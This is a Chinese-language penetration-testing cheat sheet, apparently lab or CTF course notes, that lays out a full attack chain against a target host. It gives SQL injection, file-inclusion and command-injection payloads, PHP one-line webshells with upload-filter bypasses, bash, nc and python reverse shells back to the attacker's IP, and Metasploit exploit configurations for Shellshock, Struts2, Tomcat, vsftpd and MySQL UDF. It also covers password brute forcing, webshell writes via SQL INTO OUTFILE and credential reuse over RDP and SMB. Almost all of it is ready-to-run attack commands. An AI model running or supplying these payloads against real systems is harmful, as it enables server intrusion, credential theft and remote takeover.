# 网络安全攻击渗透

## 1. 侦察

```
nmap -sV -p- 靶机IP
```
【功能】全端口服务版本扫描，识别开放端口及服务。
【变种】`nmap -sV -p 80,443,8080 靶机IP` 快速扫常见端口
【变种】`nmap -sS -p- 靶机IP` SYN 半开扫描
【变种】`nmap -sC -sV -p- 靶机IP` 加默认脚本

```
whatweb -v http://靶机IP:端口
```
【功能】识别 Web 指纹：CMS、框架、服务器、版本。
【变种】`whatweb -a 3 http://靶机IP:端口` 激进模式
【变种】`whatweb --log-brief=out.txt http://靶机IP:端口` 输出到文件

```
nikto -h http://靶机IP:端口
```
【功能】Web 服务器漏洞扫描。
【变种】`nikto -h http://靶机IP:端口 -ssl` HTTPS 目标
【变种】`nikto -h http://靶机IP:端口 -Tuning 123` 指定扫描类型

```
gobuster dir -u http://靶机IP:端口 -w /usr/share/wordlists/dirb/common.txt -x php,html,txt,bak,zip
```
【功能】目录/文件爆破。
【变种】`gobuster dir ... -t 50` 多线程
【变种】`gobuster dir ... -s 200,301,302` 只显示指定状态码
【变种】`gobuster vhost -u http://靶机IP -w 字典` 虚拟主机爆破

```
dirb http://靶机IP:端口 /usr/share/wordlists/dirb/common.txt
```
【功能】目录爆破，与 gobuster 功能重叠。
【变种】`dirb http://靶机IP:端口 字典 -X .php,.bak` 指定扩展名
【变种】`dirb http://靶机IP:端口 -o out.txt` 输出到文件

---

## 2. 看页面内容、抓参数/上传点

```
curl -sS -b cookie.txt "http://靶机IP:端口/page.php" | grep -oE 'href="[^"]*"|name="[^"]*"|action="[^"]*"'
```
【功能】带 Cookie 请求页面，提取链接、表单 name、action。
【变种】`grep -oE 'src="[^"]*"'` 提取资源地址
【变种】`grep -oE '<input[^>]*>'` 提取 input 标签
【变种】`grep -oE '(fetch|ajax|url)\s*[:(]\s*["'\''][^"'\'']+'` 提取 AJAX 接口

```
curl -sS -b cookie.txt "http://靶机IP:端口/page.php" | grep -oE '<input[^>]*>'
```
【功能】提取页面 input 标签，定位表单字段。
【变种】`grep -oE '<textarea[^>]*>'` 提取文本域
【变种】`grep -oE '<select[^>]*>'` 提取下拉框

```
curl -sS -b cookie.txt "http://靶机IP:端口/" | grep -oE '(fetch|ajax|url)\s*[:(]\s*["'\''][^"'\'']+'
```
【功能】提取前端 JS 中的 AJAX/fetch 请求地址。
【变种】`grep -oE 'XMLHttpRequest[^;]*'` 提取 XHR 调用
【变种】`grep -oE '/api/[a-zA-Z0-9_/]+'` 提取 API 路径

```
curl -sS -o /dev/null -w "%{http_code}\n" "http://靶机IP:端口/admin.php"
```
【功能】仅输出状态码，探测文件是否存在。
【变种】`-w "%{http_code} %{size_download}\n"` 状态码+响应大小
【变种】`-b cookie.txt` 带 Cookie 探测

---

## 3. 手动确认漏洞

```
curl -sS -b cookie.txt -G --data-urlencode "id=1'" --data-urlencode "Submit=Submit" "http://靶机IP:端口/vuln.php" | grep -i "error\|warning"
```
【功能】SQL 注入单引号报错测试。
【变种】`id=1"` 双引号测试
【变种】`id=1'--` 注释符测试
【变种】`id=1')` 括号闭合测试

```
curl -sS -b cookie.txt -G --data-urlencode "id=1' and '1'='1" --data-urlencode "Submit=Submit" "http://靶机IP:端口/vuln.php"
```
【功能】SQL 注入布尔真条件基准响应。
【变种】`id=1' and '1'='2` 布尔假对比
【变种】`id=1' and sleep(3)--` 时间盲注
【变种】`id=1' and 1=1--` 数字型布尔

```
curl -sS -b cookie.txt -G --data-urlencode "file=/etc/passwd" "http://靶机IP:端口/vuln.php"
```
【功能】文件包含漏洞测试，读取系统文件。
【变种】`file=../../../../etc/passwd` 路径穿越
【变种】`file=php://filter/convert.base64-encode/resource=index.php` 伪协议读源码
【变种】`file=/proc/self/environ` 读环境变量

```
curl -sS -b cookie.txt -G --data-urlencode "cmd=id" "http://靶机IP:端口/vuln.php"
```
【功能】命令注入测试。
【变种】`cmd=;id` 分号拼接
【变种】`cmd=|id` 管道拼接
【变种】`cmd=$(id)` 命令替换
【变种】`cmd=&&id` 逻辑与拼接

---

## 4. SQLmap 利用

```
sqlmap -u "http://靶机IP:端口/vuln.php?id=1&Submit=Submit" --cookie="PHPSESSID=xxx; security=low" --batch --dbs
```
【功能】SQLmap 自动化注入，枚举数据库。
【变种】`--batch -D 库名 --tables` 枚举表
【变种】`--batch -D 库名 -T 表名 --dump` 导出数据
【变种】`--batch --os-shell` 尝试系统 shell
【变种】`--batch --level=5 --risk=3` 提高检测级别
【变种】`--batch --technique=BEUST` 指定注入技术
【变种】`--batch --tamper=space2comment` 绕过 WAF

---

## 5. 文件上传 → WebShell → 反弹

```
echo '<?php system($_GET["c"]); ?>' > shell.php
```
【功能】生成一句话 WebShell。
【变种】`echo '<?php eval($_POST["c"]); ?>' > shell.php` POST 型
【变种】`echo '<?php echo shell_exec($_GET["c"]); ?>' > shell.php` shell_exec 变种
【变种】`echo '<?php passthru($_GET["c"]); ?>' > shell.php` passthru 变种

```
curl -sS -b cookie.txt -F "uploaded=@shell.php" -F "Upload=Upload" "http://靶机IP:端口/upload.php"
```
【功能】multipart 表单上传文件。
【变种】`-F "uploaded=@shell.php;type=image/jpeg"` 伪造 MIME
【变种】`-F "uploaded=@shell.php.jpg"` 双后缀绕过
【变种】`-F "uploaded=@shell.phtml"` 替代后缀

```
curl -sS "http://靶机IP:端口/uploads/shell.php?c=id"
```
【功能】访问 WebShell 执行命令。
【变种】`?c=whoami` 查看用户
【变种】`?c=uname -a` 查看内核
【变种】`?c=cat /etc/passwd` 读用户列表

```
nc -lvnp 4444
```
【功能】本地监听 4444 端口，等待反弹 Shell。
【变种】`nc -lvnp 4444 -e /bin/bash` 支持 -e 时直接弹 shell
【变种】`rlwrap nc -lvnp 4444` 带 readline 支持

```
curl -sS "http://靶机IP:端口/uploads/shell.php?c=bash+-i+>%26+/dev/tcp/本机IP/4444+0>%261"
```
【功能】利用 bash 内置 /dev/tcp 触发反弹 Shell。
【变种】`bash -c 'bash -i >& /dev/tcp/本机IP/4444 0>&1'` 经典反弹
【变种】`nc -e /bin/bash 本机IP 4444` nc 反弹
【变种】`python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("本机IP",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/bash"])'` python 反弹

---

## 6. 升级 TTY

```
python3 -c 'import pty; pty.spawn("/bin/bash")'
```
【功能】在反弹 Shell 中升级为交互式 TTY。
【变种】`python3 -c 'import pty; pty.spawn("/bin/sh")'` 使用 sh
【变种】`script /dev/null -c bash` script 方式升级 TTY

```
stty raw -echo; fg
```
【功能】本地终端设置 raw 模式，配合 fg 恢复交互式 shell。
【变种】`stty sane` 终端显示错乱时恢复

```
export TERM=xterm
```
【功能】设置终端类型，修复方向键和清屏。
【变种】`export TERM=xterm-256color` 支持更多颜色
【变种】`export TERM=screen` 兼容 screen/tmux

```
stty sane
export TERM=xterm
```
【功能】显示错乱时恢复终端并重设类型。
【变种】`reset` 重置终端
【变种】`stty -a` 查看当前终端设置

---

## 7. 提权枚举

```
id
```
【功能】查看当前用户及所属组。
【变种】`whoami` 查看当前用户名
【变种】`groups` 查看所属组
【变种】`id 用户名` 查看指定用户信息

```
whoami
```
【功能】查看当前用户名。
【变种】`hostname` 查看主机名
【变种】`id` 查看用户及组信息

```
sudo -n -l
```
【功能】非交互列出可执行的 sudo 命令。
【变种】`sudo -l` 交互式列出 sudo 权限

```
cat /etc/passwd
```
【功能】读取系统用户列表。
【变种】`cat /etc/shadow` 读取密码哈希（需 root）
【变种】`cat /etc/group` 查看组信息
【变种】`grep -v nologin /etc/passwd` 筛选可登录用户

```
find / -perm -4000 -type f 2>/dev/null
```
【功能】查找 SUID 文件。
【变种】`find / -perm -2000 -type f 2>/dev/null` SGID 文件
【变种】`find / -perm -u=s -type f 2>/dev/null` 另一种 SUID 写法

```
find / -writable -type f 2>/dev/null | grep -E '\.sh$|\.py$|cron'
```
【功能】查找可写脚本/cron 文件。
【变种】`find / -writable -type d 2>/dev/null` 可写目录
【变种】`find / -perm -o+w -type f 2>/dev/null` 全局可写文件

```
ls -la /tmp /var/tmp
```
【功能】查看临时目录权限与内容。
【变种】`ls -la /dev/shm` 查看共享内存目录
【变种】`ls -la /var/spool/cron` 查看 cron 目录

```
env
```
【功能】查看环境变量，寻找敏感信息。
【变种】`env | grep -i pass` 筛选密码相关变量
【变种】`env | grep -i flag` 筛选 flag 相关变量
【变种】`cat /proc/self/environ` 查看进程环境变量

---

## 8. 找 flag

```
find /var/www /var/lib /home /tmp /opt -iname "*flag*" 2>/dev/null
```
【功能】按文件名搜索 flag。
【变种】`find / -iname "*flag*" 2>/dev/null` 全盘搜索
【变种】`grep -r "flag{" / 2>/dev/null` 按内容搜索
【变种】`find / -name "*.txt" 2>/dev/null | xargs grep -l "flag" 2>/dev/null` txt 内容搜索

```
ls -la / /root /home 2>/dev/null
```
【功能】查看根目录、root、home 内容。
【变种】`ls -la /var/www/html` 查看 Web 目录
【变种】`ls -la /opt /srv` 查看部署目录

```
cat /flag /root/flag.txt /home/*/flag* 2>/dev/null
```
【功能】读取常见 flag 路径。
【变种】`cat /var/www/html/flag.php 2>/dev/null` Web 目录 flag
【变种】`cat /proc/1/environ 2>/dev/null` 进程环境变量中的 flag
【变种】`env | grep -i flag` 环境变量中的 flag

---

## 9. 端口专项（去重版）

### 9.1 80 — HTTP（仅 Metasploit 与端口特有）

```
use auxiliary/scanner/http/http_version
set RHOSTS 靶机IP
set RPORT 80
run
```
【功能】HTTP 服务版本扫描。
【变种】`use auxiliary/scanner/http/http_header` 抓响应头
【变种】`use auxiliary/scanner/http/title` 抓页面标题
【变种】`use auxiliary/scanner/http/robots_txt` 抓 robots.txt

```
use auxiliary/scanner/http/dir_scanner
set RHOSTS 靶机IP
set RPORT 80
set DICTIONARY /usr/share/wordlists/dirb/common.txt
run
```
【功能】msf 内置目录扫描。
【变种】`use auxiliary/scanner/http/files_dir` 文件目录扫描
【变种】`use auxiliary/scanner/http/backup_file` 备份文件扫描
【变种】`use auxiliary/scanner/http/http_put` 检测 PUT 上传

```
use auxiliary/scanner/http/http_login
set RHOSTS 靶机IP
set RPORT 80
set AUTH_URI /admin/
set USER_FILE users.txt
set PASS_FILE rockyou.txt
run
```
【功能】HTTP Basic/Digest 认证爆破。
【变种】`set AUTH_TYPE Basic` 指定认证类型
【变种】`set STOP_ON_SUCCESS true` 命中即停

```
use auxiliary/scanner/http/wordpress_scanner
set RHOSTS 靶机IP
run
```
【功能】WordPress 站点扫描。
【变种】`use auxiliary/scanner/http/wordpress_login_enum` 登录枚举
【变种】`use auxiliary/scanner/http/wordpress_xmlrpc_login` XML-RPC 登录爆破

```
use exploit/unix/webapp/php_include
set RHOSTS 靶机IP
set RPORT 80
set URI /vuln.php?file=*
set PATH /var/www/html/
set PHPURI /shell.php
set PAYLOAD php/meterpreter/reverse_tcp
set LHOST 本机IP
set LPORT 4444
run
```
【功能】PHP 文件包含漏洞利用。
【变种】`set PATH /tmp/` 换可写目录
【变种】`set PAYLOAD php/reverse_php` 换反弹 payload
【变种】`check` 先检测

```
use exploit/multi/http/php_cgi_arg_injection
set RHOSTS 靶机IP
set RPORT 80
set PAYLOAD php/meterpreter/reverse_tcp
set LHOST 本机IP
set LPORT 4444
run
```
【功能】PHP-CGI 参数注入（CVE-2012-1823）利用。
【变种】`set TARGETURI /index.php` 指定路径
【变种】`check` 先检测

```
use exploit/multi/http/apache_mod_cgi_bash_env_exec
set RHOSTS 靶机IP
set RPORT 80
set TARGETURI /cgi-bin/status
set PAYLOAD linux/x86/meterpreter/reverse_tcp
set LHOST 本机IP
set LPORT 4444
run
```
【功能】Shellshock（CVE-2014-6271）CGI 利用。
【变种】`set TARGETURI /cgi-bin/` 换 CGI 路径
【变种】`check` 先检测

```
use auxiliary/scanner/http/svn_scanner
set RHOSTS 靶机IP
set RPORT 80
run
```
【功能】SVN 源码泄露扫描。
【变种】`use auxiliary/scanner/http/git_scanner` Git 源码泄露
【变种】`use auxiliary/scanner/http/backup_file` 备份文件扫描

---

### 9.2 443 — HTTPS（TLS 差异 + Metasploit）

```
nmap --script ssl-cert,ssl-enum-ciphers -p 443 靶机IP
```
【功能】证书与加密套件枚举。
【变种】`nmap -sC -sV -p 443 靶机IP` 加默认脚本

```
openssl s_client -connect 靶机IP:443 -servername 靶机IP
```
【功能】查看 TLS 证书链、协议版本、加密套件。
【变种】`openssl s_client -connect 靶机IP:443 -showcerts` 显示完整证书
【变种】`openssl s_client -connect 靶机IP:443 -tls1_2` 指定 TLS 版本测试

```
curl -sS -k -b cookie.txt "https://靶机IP/page.php"
```
【功能】带 Cookie 请求 HTTPS 页面，`-k` 忽略证书。
【变种】`-L` 跟随重定向
【变种】`-c cookie.txt` 写回 Cookie
【变种】`-w "%{http_code}\n" -o /dev/null` 仅看状态码

```
use auxiliary/scanner/http/http_version
set RHOSTS 靶机IP
set RPORT 443
set SSL true
run
```
【功能】HTTPS 服务版本扫描。
【变种】`use auxiliary/scanner/http/http_header` 抓响应头，`set SSL true`
【变种】`use auxiliary/scanner/http/title` 抓标题，`set SSL true`
【变种】`use auxiliary/scanner/http/robots_txt` 抓 robots.txt，`set SSL true`

```
use auxiliary/scanner/http/dir_scanner
set RHOSTS 靶机IP
set RPORT 443
set SSL true
set DICTIONARY /usr/share/wordlists/dirb/common.txt
run
```
【功能】HTTPS 目录扫描。
【变种】`use auxiliary/scanner/http/files_dir` 文件目录扫描，`set SSL true`
【变种】`use auxiliary/scanner/http/backup_file` 备份文件扫描，`set SSL true`

```
use auxiliary/scanner/http/http_login
set RHOSTS 靶机IP
set RPORT 443
set SSL true
set AUTH_URI /admin/
set USER_FILE users.txt
set PASS_FILE rockyou.txt
run
```
【功能】HTTPS Basic/Digest 认证爆破。
【变种】`set AUTH_TYPE Basic` 指定认证类型
【变种】`set STOP_ON_SUCCESS true` 命中即停

```
use auxiliary/scanner/ssl/openssl_heartbleed
set RHOSTS 靶机IP
set RPORT 443
run
```
【功能】Heartbleed（CVE-2014-0160）检测与信息泄露。
【变种】`set VERBOSE true` 输出泄露内容
【变种】`set LEAK_COUNT 10` 控制泄露次数

```
use auxiliary/scanner/http/ssl_version
set RHOSTS 靶机IP
set RPORT 443
run
```
【功能】检测 SSL/TLS 协议版本支持。
【变种】`use auxiliary/scanner/http/ssl` 综合 SSL 扫描

```
use exploit/multi/http/php_include
set RHOSTS 靶机IP
set RPORT 443
set SSL true
set URI /vuln.php?file=*
set PATH /var/www/html/
set PHPURI /shell.php
set PAYLOAD php/meterpreter/reverse_tcp
set LHOST 本机IP
set LPORT 4444
run
```
【功能】HTTPS 站点 PHP 文件包含利用。
【变种】`set PATH /tmp/` 换可写目录
【变种】`set PAYLOAD php/reverse_php` 换反弹 payload
【变种】`check` 先检测

```
use exploit/multi/http/apache_mod_cgi_bash_env_exec
set RHOSTS 靶机IP
set RPORT 443
set SSL true
set TARGETURI /cgi-bin/status
set PAYLOAD linux/x86/meterpreter/reverse_tcp
set LHOST 本机IP
set LPORT 4444
run
```
【功能】HTTPS 站点 Shellshock CGI 利用。
【变种】`set TARGETURI /cgi-bin/` 换 CGI 路径
【变种】`check` 先检测

```
use exploit/multi/http/struts2_content_type_ognl
set RHOSTS 靶机IP
set RPORT 443
set SSL true
set TARGETURI /index.action
set PAYLOAD linux/x86/meterpreter/reverse_tcp
set LHOST 本机IP
set LPORT 4444
run
```
【功能】Struts2 Content-Type OGNL RCE。
【变种】`use exploit/multi/http/struts2_code_exec_showcase` Showcase RCE
【变种】`use exploit/multi/http/struts2_namespace_ognl` Namespace OGNL
【变种】`check` 先检测

```
use exploit/multi/http/tomcat_mgr_upload
set RHOSTS 靶机IP
set RPORT 443
set SSL true
set HttpUsername tomcat
set HttpPassword tomcat
set PAYLOAD java/meterpreter/reverse_tcp
set LHOST 本机IP
set LPORT 4444
run
```
【功能】Tomcat Manager 弱口令上传 WAR 获取 shell。
【变种】`use exploit/multi/http/tomcat_mgr_deploy` 部署 WAR
【变种】`set TARGETURI /manager/html` 换管理路径

```
use exploit/multi/http/jenkins_script_console
set RHOSTS 靶机IP
set RPORT 443
set SSL true
set TARGETURI /jenkins/
set PAYLOAD java/meterpreter/reverse_tcp
set LHOST 本机IP
set LPORT 4444
run
```
【功能】Jenkins Script Console 未授权 RCE。
【变种】`set TARGETURI /` 换 Jenkins 根路径
【变种】`check` 先检测

---

### 9.3 3306 — MySQL

#### 侦察与连接

```
nmap -sV -p 3306 靶机IP
```
【功能】探测 3306 端口 MySQL 服务及版本。
【变种】`nmap -sC -sV -p 3306 靶机IP` 加默认脚本
【变种】`nmap --script mysql-info -p 3306 靶机IP` 获取 MySQL 协议信息
【变种】`nmap --script mysql-empty-password -p 3306 靶机IP` 检测空密码
【变种】`nmap --script mysql-enum -p 3306 靶机IP` 枚举用户

```
mysql -h 靶机IP -P 3306 -u root -p
```
【功能】命令行连接 MySQL，交互输入密码。
【变种】`mysql -h 靶机IP -u root -p密码` 密码直接写在命令行
【变种】`mysql -h 靶机IP -u root --skip-password` 无密码连接
【变种】`mysql -h 靶机IP -u root -e "show databases;"` 非交互执行 SQL
【变种】`mysql --ssl-mode=DISABLED -h 靶机IP -u root -p` 禁用 SSL 连接

```
mysql -h 靶机IP -u root -p -e "select version(); select user();"
```
【功能】连接后查看数据库版本与当前用户。
【变种】`select @@version_compile_os;` 查看操作系统
【变种】`select @@datadir;` 查看数据目录
【变种】`select @@plugin_dir;` 查看插件目录

#### 弱口令与认证爆破

```
hydra -l root -P /usr/share/wordlists/rockyou.txt mysql://靶机IP
```
【功能】MySQL 弱口令爆破。
【变种】`hydra -L users.txt -P pass.txt mysql://靶机IP` 多用户字典
【变种】`hydra -l root -p "" mysql://靶机IP` 空密码测试
【变种】`hydra -l root -P pass.txt -t 4 mysql://靶机IP` 控制并发

```
nmap --script mysql-brute -p 3306 靶机IP --script-args userdb=users.txt,passdb=pass.txt
```
【功能】Nmap 脚本进行 MySQL 凭据爆破。
【变种】`--script mysql-empty-password` 仅检测空密码
【变种】`--script mysql-enum` 枚举用户

#### Metasploit 专项

```
msfconsole
```
【功能】启动 Metasploit 控制台。
【变种】`msfconsole -q` 静默启动
【变种】`msfconsole -r script.rc` 启动执行 rc 脚本

```
search mysql
```
【功能】搜索 MySQL 相关模块。
【变种】`search type:auxiliary mysql` 只搜辅助模块
【变种】`search type:exploit mysql` 只搜利用模块
【变种】`search mysql login` 搜登录相关模块

```
use auxiliary/scanner/mysql/mysql_version
set RHOSTS 靶机IP
set RPORT 3306
run
```
【功能】MySQL 版本扫描。
【变种】`set THREADS 10` 提高并发
【变种】`set RHOSTS 192.168.1.0/24` 网段批量扫描

```
use auxiliary/scanner/mysql/mysql_login
set RHOSTS 靶机IP
set RPORT 3306
set USERNAME root
set PASS_FILE /usr/share/wordlists/rockyou.txt
set STOP_ON_SUCCESS true
run
```
【功能】MySQL 登录凭据爆破。
【变种】`set USER_FILE users.txt` 多用户字典
【变种】`set PASSWORD ""` 空密码测试
【变种】`set USERPASS_FILE userpass.txt` 组合字典
【变种】`set THREADS 10` 提高并发
【变种】`set VERBOSE true` 显示每次尝试

```
use auxiliary/scanner/mysql/mysql_hashdump
set RHOSTS 靶机IP
set RPORT 3306
set USERNAME root
set PASSWORD 密码
run
```
【功能】已获得凭据后导出 MySQL 用户哈希。
【变种】`use auxiliary/admin/mysql/mysql_sql` 直接执行 SQL
【变种】`use auxiliary/scanner/mysql/mysql_schemadump` 导出库表结构

```
use auxiliary/admin/mysql/mysql_sql
set RHOSTS 靶机IP
set RPORT 3306
set USERNAME root
set PASSWORD 密码
set SQL "select user,password from mysql.user;"
run
```
【功能】通过 msf 执行任意 SQL 语句。
【变种】`set SQL "show databases;"` 查看数据库
【变种】`set SQL "select @@version;"` 查看版本
【变种】`set SQL "select load_file('/etc/passwd');"` 读取文件

```
use exploit/multi/mysql/mysql_udf_payload
set RHOSTS 靶机IP
set RPORT 3306
set USERNAME root
set PASSWORD 密码
set PAYLOAD linux/x86/meterpreter/reverse_tcp
set LHOST 本机IP
set LPORT 4444
run
```
【功能】MySQL UDF 提权/加载 payload 获取 shell（需 FILE 权限与插件目录可写）。
【变种】`use exploit/windows/mysql/mysql_mof` Windows MOF 提权
【变种】`use exploit/linux/mysql/mysql_yassl_getname` Yassl 栈溢出
【变种】`check` 先检测

```
use auxiliary/scanner/mysql/mysql_writable_dirs
set RHOSTS 靶机IP
set RPORT 3306
set USERNAME root
set PASSWORD 密码
run
```
【功能】检测 MySQL 可写目录，为 UDF/写文件提权做准备。
【变种】`use auxiliary/scanner/mysql/mysql_file_enum` 枚举可读文件
【变种】`use auxiliary/scanner/mysql/mysql_udf_enum` 检测 UDF 可用性

#### 手工 SQL 利用

```
show databases;
```
【功能】列出所有数据库。
【变种】`select schema_name from information_schema.schemata;` 另一种写法
【变种】`show databases like '%flag%';` 筛选含 flag 的库

```
use 库名;
show tables;
```
【功能】进入库并列出表。
【变种】`select table_name from information_schema.tables where table_schema='库名';`
【变种】`show tables like '%user%';` 筛选表

```
select * from 表名;
```
【功能】查看表内容。
【变种】`select * from 表名 limit 10;` 限制行数
【变种】`select group_concat(column_name) from information_schema.columns where table_name='表名';` 查列名

```
select load_file('/etc/passwd');
```
【功能】利用 FILE 权限读取服务器文件。
【变种】`select load_file('/var/www/html/config.php');` 读配置文件
【变种】`select load_file('/flag');` 读 flag
【变种】`select hex(load_file('/etc/passwd'));` 避免乱码

```
select '<?php system($_GET["c"]); ?>' into outfile '/var/www/html/shell.php';
```
【功能】利用 FILE 权限写 WebShell 到 Web 目录。
【变种】`into dumpfile '/var/www/html/shell.php'` 写二进制内容
【变种】`select '<?php eval($_POST["c"]); ?>' into outfile '/var/www/html/s.php';` 另一句话变种
【变种】`select @@secure_file_priv;` 先查可写路径限制

```
select user,host,authentication_string from mysql.user;
```
【功能】查看 MySQL 用户与密码哈希。
【变种】`select user,host,password from mysql.user;` 旧版本字段名
【变种】`show grants for 'root'@'localhost';` 查看权限

```
select @@version, @@version_compile_os, @@datadir, @@plugin_dir;
```
【功能】查看版本、系统、数据目录、插件目录。
【变种】`select @@secure_file_priv;` 查看文件读写限制
【变种】`select @@global.secure_file_priv;` 全局变量写法

#### 写 Webshell / 读文件权限验证

```
select @@secure_file_priv;
```
【功能】确认 MySQL 允许文件读写的位置。
【变种】空值表示不限制；具体路径表示只能在该目录读写
【变种】`select @@global.secure_file_priv;`

```
show variables like '%secure%';
```
【功能】查看安全相关变量。
【变种】`show variables like '%plugin%';` 查看插件目录
【变种】`show variables like '%datadir%';` 查看数据目录

```
select load_file('/var/www/html/config.php');
```
【功能】读取 Web 配置文件，获取数据库/后台凭据。
【变种】`select load_file('/var/www/html/wp-config.php');` WordPress 配置
【变种】`select load_file('/etc/shadow');` 需 root 权限

```
select '<?php system($_GET["c"]); ?>' into outfile '/var/www/html/shell.php';
```
【功能】写 WebShell。
【变种】`into outfile '/var/www/html/uploads/shell.php'` 换上传目录
【变种】`into dumpfile '/var/www/html/shell.php'` 避免转义
【变种】写完访问 `curl http://靶机IP/shell.php?c=id`

---

### 9.4 21 — FTP（按课件流程：Nmap 匿名探测 → msf 匿名读取 → 获取凭据）

#### STEP 1：Nmap 探测匿名 FTP 登录

```
nmap -p 21 --script ftp-anon 靶机IP
```
【功能】探测 21 端口 FTP 是否允许匿名登录，并列出根目录文件。
【变种】`nmap -sV -p 21 靶机IP` 仅探测服务版本
【变种】`nmap -sC -sV -p 21 靶机IP` 加默认脚本
【变种】`nmap -p 21 --script ftp-anon,ftp-vsftpd-backdoor 靶机IP` 同时检测后门

课件输出关键点：
- `21/tcp open ftp`
- `ftp-anon: Anonymous FTP login allowed (FTP code 230)`
- 列出文件：`FileZilla Server Interface...`、`FileZilla Server.exe` 等

#### STEP 2：Metasploit 选择并配置匿名 FTP 扫描模块

```
msfconsole
```
【功能】启动 Metasploit 控制台。
【变种】`msfconsole -q` 静默启动
【变种】`msfconsole -r script.rc` 启动时执行 rc 脚本

```
search scanner/ftp/anonymous
```
【功能】搜索 FTP 匿名登录扫描模块。
【变种】`search ftp anonymous` 关键词搜索
【变种】`search type:auxiliary ftp` 列出所有 FTP 辅助模块

```
use auxiliary/scanner/ftp/anonymous
```
【功能】加载 FTP 匿名登录扫描模块。
【变种】`use auxiliary/scanner/ftp/ftp_version` FTP 版本扫描
【变种】`use auxiliary/scanner/ftp/ftp_login` FTP 凭据爆破

```
show options
```
【功能】查看模块参数。
【变种】`show advanced` 查看高级参数
【变种】`show info` 查看模块说明

```
set RHOSTS 靶机IP
```
【功能】设置目标主机地址（课件示例：`172.16.20.201`）。
【变种】`set RHOSTS 192.168.1.0/24` 网段批量扫描
【变种】`setg RHOSTS 靶机IP` 全局设置目标

```
set RPORT 21
```
【功能】设置目标 FTP 端口。
【变种】`set RPORT 2121` 非默认端口

```
set FTPUSER anonymous
```
【功能】设置匿名用户名（课件默认 `anonymous`）。
【变种】`set FTPUSER ftp` 使用 ftp 用户
【变种】`set FTPUSER 用户名` 指定其他用户

```
set FTPPASS mozilla@example.com
```
【功能】设置匿名密码（课件默认 `mozilla@example.com`）。
【变种】`set FTPPASS anonymous@` 常见匿名密码
【变种】`set FTPPASS 空` 尝试空密码

```
set THREADS 1
```
【功能】设置并发线程数（课件为 1）。
【变种】`set THREADS 10` 多目标时提高并发

```
run
```
【功能】执行扫描，验证匿名登录（FTP 220/230 响应）。
【变种】`check` 仅检测不执行
【变种】`exploit` 与 run 等价

#### STEP 3：匿名登录读取 FTP 共享文件，提取凭据

```
ftp 靶机IP
```
【功能】使用匿名账号交互式登录 FTP，查看共享目录。
【变种】`ftp -n 靶机IP` 手动输入 USER/PASS
【变种】`ftp anonymous@靶机IP` 指定匿名用户

```
anonymous
mozilla@example.com
```
【功能】匿名登录时输入用户名与密码（课件默认凭据）。
【变种】`anonymous` + 空密码
【变种】`ftp` + `ftp`

```
ls
```
【功能】列出 FTP 共享目录文件。
【变种】`dir` 列出详细信息
【变种】`ls -la` 显示隐藏文件

```
get passwd_backup.txt
```
【功能】下载共享目录中的凭据备份文件。
【变种】`mget *.txt` 批量下载文本文件
【变种】`binary` 后 `get 文件名` 下载二进制文件
【变种】`prompt off` + `mget *` 批量下载全部文件

```
bye
```
【功能】退出 FTP 会话。
【变种】`quit` 退出
【变种】`exit` 退出

```
cat passwd_backup.txt
```
【功能】本地查看下载的文件内容，提取凭据。
【变种】`cat *.txt` 批量查看
【变种】`grep -i pass passwd_backup.txt` 筛选密码相关行
【变种】`strings passwd_backup.txt` 提取可打印字符

课件输出关键点：
- FTP 文件：`passwd_backup.txt`
- 文件内容：`the username and password for remote desktop is peter / peter`
- 得到凭据：`peter / peter`（用于后续远程桌面/其他服务登录）

#### STEP 4：读取权限后的后续利用

```
xfreerdp /v:靶机IP /u:peter /p:peter
```
【功能】使用拿到的 `peter/peter` 尝试远程桌面登录（RDP 3389）。
【变种】`rdesktop -u peter -p peter 靶机IP` 另一种 RDP 客户端
【变种】`ssh peter@靶机IP` 若为 Linux 则尝试 SSH 登录

```
hydra -l peter -p peter rdp://靶机IP
```
【功能】验证 RDP 凭据可用性。
【变种】`hydra -l peter -P pass.txt ssh://靶机IP` 验证 SSH

```
smbclient -L //靶机IP -U peter%peter
```
【功能】若为 Windows，用凭据枚举 SMB 共享。
【变种】`crackmapexec smb 靶机IP -u peter -p peter` 批量验证
【变种】`evil-winrm -i 靶机IP -u peter -p peter` 若开放 WinRM

#### 补充：FTP 其他常用 Metasploit 模块与命令

```
use auxiliary/scanner/ftp/ftp_version
set RHOSTS 靶机IP
set RPORT 21
run
```
【功能】FTP 版本扫描。
【变种】`set THREADS 10` 提高并发

```
use auxiliary/scanner/ftp/ftp_login
set RHOSTS 靶机IP
set RPORT 21
set USER_FILE users.txt
set PASS_FILE rockyou.txt
set STOP_ON_SUCCESS true
run
```
【功能】FTP 弱口令爆破。
【变种】`set USERNAME admin` 固定用户爆破密码
【变种】`set PASSWORD 123456` 固定密码爆破用户

```
hydra -l 用户名 -P /usr/share/wordlists/rockyou.txt ftp://靶机IP
```
【功能】命令行 FTP 弱口令爆破。
【变种】`hydra -L users.txt -P pass.txt ftp://靶机IP` 多用户字典
【变种】`hydra -l anonymous -P pass.txt ftp://靶机IP` 匿名口令探测

```
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS 靶机IP
set RPORT 21
run
```
【功能】vsftpd 2.3.4 笑脸后门（CVE-2011-2523）获取 shell。
【变种】`set PAYLOAD cmd/unix/interact`
【变种】`check` 先检测

```
use exploit/unix/ftp/proftpd_modcopy_exec
set RHOSTS 靶机IP
set RPORT 21
set SITEPATH /var/www/html
set TMPPATH /tmp
set PAYLOAD php/meterpreter/reverse_tcp
set LHOST 本机IP
set LPORT 4444
run
```
【功能】ProFTPD mod_copy（CVE-2015-3306）复制 payload 到 Web 目录并执行。
【变种】`set SITEPATH /var/www/html` 按实际 Web 根目录调整
【变种】`check` 先检测

```
sessions -l
```
【功能】列出当前会话。
【变种】`sessions -i 1` 进入会话
【变种】`sessions -k 1` 结束会话

```
upload /本地/shell.php /var/www/html/shell.php
```
【功能】meterpreter 上传文件到靶机。
【变种】`download /etc/passwd` 下载文件
【变种】`cat /etc/passwd` 读文件

---

## 10. 三端口联动

| 场景 | 路径 |
|------|------|
| FTP 匿名可读 | `nmap --script ftp-anon` 确认 → `scanner/ftp/anonymous` 验证 → `ftp` 登录下载 `passwd_backup.txt` → 得到 `peter/peter` → RDP/SSH/SMB 登录 |
| FTP 可写 + Web 目录同源 | FTP 上传 shell.php → 80/443 访问 `http://靶机IP/uploads/shell.php?c=id` |
